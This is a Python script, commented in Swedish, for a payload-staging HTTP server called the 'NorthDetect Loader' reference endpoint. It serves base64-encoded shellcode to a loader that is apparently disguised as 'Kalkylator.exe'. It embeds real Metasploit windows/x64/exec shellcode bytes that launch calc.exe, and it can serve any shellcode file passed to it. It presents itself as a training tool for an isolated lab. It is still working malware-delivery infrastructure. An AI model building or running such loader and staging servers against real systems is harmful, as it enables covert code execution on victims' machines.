#!/usr/bin/env python3
"""NorthDetect Loader – referensendpoint: serverar en last som JSON.

Utbildningsverktyg för isolerad labbmiljö. loader.py (Kalkylator.exe) hämtar
lasten här med requests från http://<den här maskinens adress>:<port>/payload:
    GET /         {"name": ..., "payload_url": "/payload", "bytes": 296, "sha256": ...}
    GET /payload  {"payload": "<lasten i base64>"}

    python3 endpoint_server.py                              # 127.0.0.1:8000, demolasten
    python3 endpoint_server.py --host 10.0.0.5 --port 8080 --payload egen.bin
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import json
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

from identity import MenuFormatter, report

DEFAULT = ("127.0.0.1", 8000)

# Demolasten: Metasploits windows/x64/exec med CMD=C:\Windows\System32\calc.exe,
# 296 bytes. De fyra byten 229 till 232 är ändrade till E0 1D 2A 0A: hashen av
# ExitThread så som shellcoden själv räknar den. Lasten avslutar därför bara sin
# egen tråd. Samma bytes som src/payload_demo.h höll i version 0.1.0 och 0.2.0.
# SHA-256 8aa47dcf594680ceb9f7e68d8468065109f4b75388d884949a1568675a9b72b2
DEMO_PAYLOAD = bytes.fromhex(
    "fc4883e4f0e8c0000000415141505251564831d265488b5260488b5218488b5220488b7250"
    "480fb74a4a4d31c94831c0ac3c617c022c2041c1c90d4101c1e2ed524151488b52208b423c"
    "4801d08b80880000004885c074674801d0508b4818448b40204901d0e35648ffc9418b3488"
    "4801d64d31c94831c0ac41c1c90d4101c138e075f14c034c24084539d175d858448b402449"
    "01d066418b0c48448b401c4901d0418b04884801d0415841585e595a41584159415a4883ec"
    "204152ffe05841595a488b12e957ffffff5d48ba0100000000000000488d8d0101000041ba"
    "318b6f87ffd5bbe01d2a0a41baa695bd9dffd54883c4283c067c0a80fbe07505bb4713726f"
    "6a00594189daffd5433a5c57696e646f77735c53797374656d33325c63616c632e65786500")


def make_handler(payload: bytes) -> type[BaseHTTPRequestHandler]:
    """En förfrågningshanterare som svarar med lasten som JSON på /payload."""
    document = json.dumps({"payload": base64.b64encode(payload).decode("ascii")}).encode("utf-8")
    start = json.dumps({"name": "NorthDetect Loader reference endpoint", "payload_url": "/payload",
                        "bytes": len(payload), "sha256": hashlib.sha256(payload).hexdigest()}).encode("utf-8")

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            body, status = {"/": (start, 200), "/payload": (document, 200)}.get(
                self.path, (b'{"error": "not found"}', 404))
            # Loggningen kommer före svaret: den som frågar ska kunna läsa raden så fort svaret är klart.
            report("info", f"{self.client_address[0]} GET {self.path} {status} "
                           f"{self.headers.get('User-Agent', '-')}")
            self.send_response(status)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *arguments):  # varje förfrågan skrivs ovan med [INFO ]
            pass

    return Handler


def serve(host: str, port: int, payload: bytes) -> ThreadingHTTPServer:
    """En endpoint på host:port som inte är startad. Anroparen kör serve_forever()."""
    return ThreadingHTTPServer((host, port), make_handler(payload))


def main(argv: list[str] | None = None) -> int:
    arguments = list(sys.argv[1:]) if argv is None else argv
    sys.stdout.reconfigure(line_buffering=True)  # varje förfrågan syns direkt också i en fil
    parser = argparse.ArgumentParser(description="The reference endpoint: serves a payload as JSON.",
                                     formatter_class=MenuFormatter)
    parser.add_argument("--host", default=DEFAULT[0],
                        help="address to listen on (default: 127.0.0.1; the lab network's address "
                             "of this machine for a loader on another machine)")
    parser.add_argument("--port", type=int, default=DEFAULT[1], help="port to listen on (default: 8000)")
    parser.add_argument("--payload",
                        help="raw shellcode in a .bin file, for an isolated lab only. Without it "
                             "the demo payload is used")
    args = parser.parse_args(arguments)

    if args.payload:
        path = Path(args.payload)
        if not path.is_file():
            report("fail", f"The payload file does not exist: {path}")
            return 2
        payload = path.read_bytes()
    else:
        payload = DEMO_PAYLOAD
    server = serve(args.host, args.port, payload)
    report("ok", f"Endpoint http://{args.host}:{args.port}/payload serves {len(payload)} bytes. "
                 "Ctrl+C stops it.")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
